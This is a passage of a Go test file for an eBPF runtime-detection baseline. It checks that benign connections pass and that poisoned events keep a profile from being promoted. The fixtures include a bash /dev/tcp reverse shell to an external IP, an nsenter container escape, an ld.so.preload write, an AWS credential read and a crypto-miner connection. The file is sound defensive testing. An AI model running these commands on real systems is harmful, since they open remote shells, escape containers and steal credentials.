			for _, tc := range []struct {
				name string
				ip   string
				port uint16
			}{
				{"loopback unseen port", "127.0.0.1", 6379},
				{"private unseen port", "10.0.0.10", 5432},
				{"link local unseen port", "169.254.1.10", 8443},
			} {
				evt := edge.event(models.RuntimeKindNetConnect)
				evt.Comm, evt.Exe, evt.DestIP, evt.DestPort = "nginx", "/usr/sbin/nginx", tc.ip, tc.port
				res := runDrift(t, state.profiles, evt)
				if res.Baseline.Deviation != nil || len(res.EmittedRuleIDs) != 0 {
					t.Errorf("%s emitted=%v deviation=%+v", tc.name, res.EmittedRuleIDs, res.Baseline.Deviation)
				}
			}
		})
	}
}

type w9PoisonCase struct {
	name string
	evt  models.RuntimeEvent
}

func w9PoisonCases(w w9Workload) []w9PoisonCase {
	memfd := w.event(models.RuntimeKindExec)
	memfd.Comm, memfd.Exe, memfd.Args = "bash", "/memfd:helian", "helian"
	redisMasq := w.event(models.RuntimeKindNetConnect)
	redisMasq.Comm, redisMasq.Exe, redisMasq.DestIP, redisMasq.DestPort = "redis-server", "/memfd:xmrig", "185.220.101.47", 9001
	preload := w.event(models.RuntimeKindFileOpen)
	preload.Comm, preload.Exe, preload.FilePath, preload.OpenFlags = "sh", "/bin/sh", "/etc/ld.so.preload", OpenFlagWrOnly|OpenFlagCreat
	canary := w.event(models.RuntimeKindFileOpen)
	canary.Comm, canary.Exe, canary.FilePath = "cat", "/usr/bin/cat", "/root/.aws/credentials"
	escape := w.event(models.RuntimeKindExec)
	escape.Comm, escape.Exe, escape.Args = "nsenter", "/usr/bin/nsenter", "nsenter -t 1 -m -u -i -n -p"
	reverse := w.event(models.RuntimeKindExec)
	reverse.Comm, reverse.Exe, reverse.Args = "bash", "/bin/bash", "bash -i >& /dev/tcp/185.220.101.47/4444 0>&1"
	offensive := w.event(models.RuntimeKindExec)
	offensive.Comm, offensive.Exe = "nmap", "/usr/bin/nmap"
	miner := w.event(models.RuntimeKindNetConnect)
	miner.Comm, miner.Exe, miner.DestIP, miner.DestPort = "worker", "/tmp/worker", "185.220.101.47", 3333
	miner.Args = "xmrig stratum+tcp://pool.example:3333"
	return []w9PoisonCase{
		{"helian memfd execution", memfd},
		{"helian redis masquerade", redisMasq},
		{"helian preload write", preload},
		{"canary trap access", canary},
		{"container escape", escape},
		{"reverse shell", reverse},
		{"offensive tooling", offensive},
		{"crypto miner c2", miner},
	}
}

func w9CleanObsEvent(w w9Workload) models.RuntimeEvent {
	evt := w.event(models.RuntimeKindExec)
	evt.Comm, evt.Exe, evt.Args = "curl", "/usr/bin/curl", "curl --version"
	return evt
}

func TestW9HoldoutPoisonedLearningBlockedFailClosed(t *testing.T) {
	cfg := BaselineConfig{}
	base := w9BaseTime()
	ci := w9CleanWorkloads(false)[0]
	canaries := []string{"/root/.aws/credentials"}

	feedClean := func(hub *w9Hub, start time.Time, offset int, count int) {
		t.Helper()
		for i := 0; i < count; i++ {
			at := start.Add(time.Duration(offset+i) * 30 * time.Minute)
			res := hub.Process(w9CleanObsEvent(ci), at)
			if res.Baseline.PoisonedEvent {
				t.Fatalf("clean observation poisoned profile at %s", at)
			}
		}
	}

	for _, tc := range w9PoisonCases(ci) {
		for _, phase := range []string{"learning", "candidate"} {
			t.Run(tc.name+"/"+phase, func(t *testing.T) {
				hub := w9NewHub(cfg, canaries)
				poisonAt := base
				cleanOffset := 1
				if phase == "candidate" {
					feedClean(hub, base, 0, 55)
					profile := hub.profiles[w9ProfileKey(&tc.evt)]
					if profile == nil || profile.Status != models.EBPFBaselineStatusCandidate {
						t.Fatalf("pre-poison profile status = %v", profile)
					}
					poisonAt = base.Add(55 * 30 * time.Minute)
					cleanOffset = 56
				}
				poisonRes := hub.Process(tc.evt, poisonAt)
				if !poisonRes.Baseline.PoisonedEvent {
					t.Fatalf("poison event did not set PoisonedEvent: %+v", poisonRes.Baseline)
				}
				feedClean(hub, base, cleanOffset, 100)
				profile := hub.profiles[w9ProfileKey(&tc.evt)]
				if profile == nil {
					t.Fatal("missing profile after poisoning")
				}
				if !profile.Poisoned {
					t.Fatal("profile.Poisoned = false")
				}
				if profile.PoisonedReason == "" {
					t.Fatal("profile.PoisonedReason is empty")
				}
				if profile.CriticalAlertCount < 1 {
					t.Fatalf("profile.CriticalAlertCount = %d, want >= 1", profile.CriticalAlertCount)
				}
				if profile.Status != models.EBPFBaselineStatusLearning {
					t.Fatalf("profile.Status = %s, want learning", profile.Status)
				}
				if profile.ObservationCount < 100 || profile.ObservedSpan() < 48*time.Hour {
					t.Fatalf("clean follow-up observations=%d span=%s", profile.ObservationCount, profile.ObservedSpan())
				}
				if err := CanPromoteEBPFBaseline(profile, cfg); err == nil {
					t.Fatal("CanPromoteEBPFBaseline returned nil for poisoned profile")
				}
				forced := CloneEBPFBaseline(profile)
				forced.Status = models.EBPFBaselineStatusCandidate
				if err := CanPromoteEBPFBaseline(forced, cfg); err == nil {
					t.Fatal("CanPromoteEBPFBaseline allowed poisoned candidate")
				}
			})
		}
	}
}
